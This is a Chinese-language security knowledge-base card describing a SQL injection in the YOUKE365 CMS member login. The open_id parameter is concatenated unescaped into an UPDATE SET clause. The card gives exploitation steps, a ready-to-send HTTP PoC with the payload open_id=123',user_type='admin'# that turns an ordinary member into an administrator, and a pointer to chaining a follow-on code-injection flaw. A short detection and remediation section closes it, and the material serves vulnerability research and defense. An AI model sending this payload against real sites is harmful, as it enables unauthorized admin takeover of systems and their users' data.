---
id: web-generic-sqli-youke365-member-login-open-id-update-set-user-type-admin
title: YOUKE365 会员登录 login 的 open_id 未转义拼进 Db->update 的 SET 子句：open_id=123',user_type='admin'# 改写 yk365_users.user_type 直接进管理员后台
type: scenario
domain: web
path: web/generic/sqli
technique: youke365-login-open-id-update-set-admin-escalation
tags:
- php
- sqli
- update
- set-clause
- privilege-escalation
- code-audit
- cms
- youke365
- login
- admin-takeover
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
affected_versions: v1.0.8 Build 20180523（原文后台截图显示的版本号，作者审计的最新版）
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-20T23:39:12+08:00'
  notes: 已对照原文与图23-30核对：login.php 的 nick_name addslashes、pass md5 比较、open_id 未过滤（图23-25）、update0 调试器 $strSql/$table/$where（图27）、open_id=123',user_type='admin'# 把 user_type 改为 admin 并登录管理后台（图28-30，后台显示 v1.0.8 Build 20180523）均与原文一致；affected_versions 取原文后台截图的 v1.0.8 Build 20180523。未实测。
url: /docs/web/generic/sqli/web-generic-sqli-youke365-member-login-open-id-update-set-user-type-admin/
draft: false
kb_aliases:
- YOUKE365 登录 open_id 注入
- open_id UPDATE 注入提权
- UPDATE SET 子句注入 user_type admin
- Db->update open_id 注入
- 会员改 user_type 管理员
- login.php open_id SQL 注入
---

## 一句话结论

YOUKE365 会员登录（`member/controller/login.php`）在 `action=login` 时：`nick_name` 有 `addslashes`、`pass` 只用于和库里密码 md5 比对，而 `$open_id = I('post.open_id')` 没做任何处理，被放进 `$data` 数组交给 `$Db->update($table, $data, $where)`，拼成 ``UPDATE `yk365_users` SET `login_time`=…, `open_id`='$open_id' WHERE user_id='…'``。在登录请求里加 `open_id=123',user_type='admin'#`，即可把 UPDATE 的 SET 子句改写为 `user_type='admin'`，普通会员立刻变成管理员并进入后台（v1.0.8 Build 20180523 实测）。

## 原理

- **入口**（`member/controller/login.php`，图 23）：`if (I('post.action') == 'login') { $nick_name = I('post.nick_name', default '', filter 'addslashes'); $user_pass = I('post.pass'); $open_id = I('post.open_id'); …`
  - `nick_name`：`addslashes` 转义，无法注入（图 24 的 `WHERE nick_name='$nick_name'`）。
  - `pass`：`$newpass = md5($user_pass)` 后与 `$user['user_pass']` 比较，无法用于注入。
  - `open_id`：I() 默认只过 `htmlspecialchars`（单引号不转义），且后续一直未再处理。
- **登录成功后的更新**（图 25）：`$data = array('login_time'=>time(), 'login_ip'=>$ip_address, 'login_count'=>$login_count, 'open_id'=>$open_id); $where = "user_id = '$user_id'"; $Db->update($table, $data, $where);`
- **Db->update 拼 SQL**（图 27，调试器看到）：
  - `$strSql = "UPDATE `$table` SET $strSql WHERE $where"`；调试器里 `$strSql = "`login_time`='1534054455', `login_ip`='2130706433', `login_count`='11', `open_id`='123''"`、`$table='yk365_users'`、`$where="user_id = '2'"`。
  - `open_id` 值里的单引号把 `'123'` 闭合，后面的内容进入 SET 子句。
- **提权**：`yk365_users` 表的 `user_type` 字段标识身份（`admin`/`member`，图 28/29）——注入 `open_id=123',user_type='admin'#` 后 SQL 变成 ``SET …, `open_id`='123',user_type='admin'#' WHERE user_id='…'``，`#` 注释掉 WHERE，`user_type` 被改为 `admin`，该账号随即可以登录管理员后台（图 30，显示“Youke365 管理后台”与登录信息）。
- **为什么能打**：整条链只需一个普通会员账号 + 登录请求里手动加 `open_id` 参数（前端登录表单本来不带它，burp 抓包加上即可，图 26）。

## 触发条件

- 目标为 YOUKE365（原文实测 v1.0.8 Build 20180523），会员登录可用。
- 有任一普通会员账号及其密码（登录成功后才会走到 `$Db->update`）。
- PHP 8.1 前 `htmlspecialchars` 默认（或未加 ENT_QUOTES）：单引号不被转义。
- 请求里 `action=login`，并手动添加 `open_id` 参数。

## 利用步骤

1. 注册会员账号，抓登录请求：`POST /member/login.html`，参数 `nick_name`、`pass`、`action=login`。
2. 在请求里手动加 `open_id=123'`（图 26 的 `nick_name=<账号>&pass=<密码>&open_id=123'&action=login`），到 `update0` 下断点确认拼出的 SQL（图 27）：``… `open_id`='123''`` 单引号未被转义。
3. 构造提权 payload：`open_id=123',user_type='admin'#` → ``UPDATE `yk365_users` SET …, `open_id`='123',user_type='admin'#' WHERE user_id='…'``。MySQL 的 `#` 注释到行尾，模板补上的那个闭合引号与 WHERE 一起被注释掉（原文 payload 即以 `#` 结尾）。
4. 查 `yk365_users` 确认该账号 `user_type` 从 `member` 变为 `admin`（图 29）。
5. 用该账号登录 `/admin/index.html` 进入管理员后台（图 30），拿到后台后继续后台功能利用（如原文后续文章中的 adver_etips 代码注入）。

## PoC

```http
POST /member/login.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

nick_name=<已注册账号>&pass=<该账号密码>&open_id=123',user_type='admin'#&action=login
```

```sql
-- 示意：open_id 注入后拼接出的 UPDATE（调试器原始 $strSql 见原理）
UPDATE `yk365_users` SET `login_time`='1534054455', `login_ip`='2130706433', `login_count`='11', `open_id`='123',user_type='admin'#' WHERE user_id = '2'
```

## 变体与关联

- 同文章其它注入点：[[web-generic-sqli-youke365-feedback-htmlspecialchars-default-single-quote-insert]]、[[web-generic-sqli-youke365-member-article-title-copy-from-copy-url-insert]]。
- 同根因通用卡：[[web-generic-sqli-insert-htmlspecialchars-single-quote-tuple-values-readback]]（htmlspecialchars 默认单引号不转义）。
- 后续：进入后台后可接 [[web-php-rce-youke365-adver-etips-unescaped-cache-php-array-code-injection]]、[[web-php-file-inclusion-youke365-pathinfo-array-merge-controller-traversal-require]]。
- 变体：其它写进 `$data` 数组的未过滤字段（`open_id` 是典型）在 UPDATE 里都可改写 SET 子句；若 WHERE 不可注释，可用 `,user_type='admin'` 后跟 `-- ` 或 `#` 处理。
- 关联既有 UPDATE 注入卡：[[web-generic-sqli-beescms-admin-ajax-order-table-field-update-injection]]（标识符注入）、[[web-generic-sqli-jizhicms-user-update-fail-open-raw-post]]（fail-open 全字段 UPDATE）。

## 检测与防御

- 修复：`I()` 默认改 `addslashes` 或参数化；`Db->update` 的值用预处理绑定；`htmlspecialchars` 加 ENT_QUOTES；登录流程不应接受额外的 `open_id` 字段写入。
- 检测：登录请求带 `open_id` 参数或含单引号/`user_type`/`#`；`yk365_users.user_type` 异常变为 admin；同一账号的 `login_count` 猛增。
- 权限：`user_type` 等权限字段只允许后台受控修改。
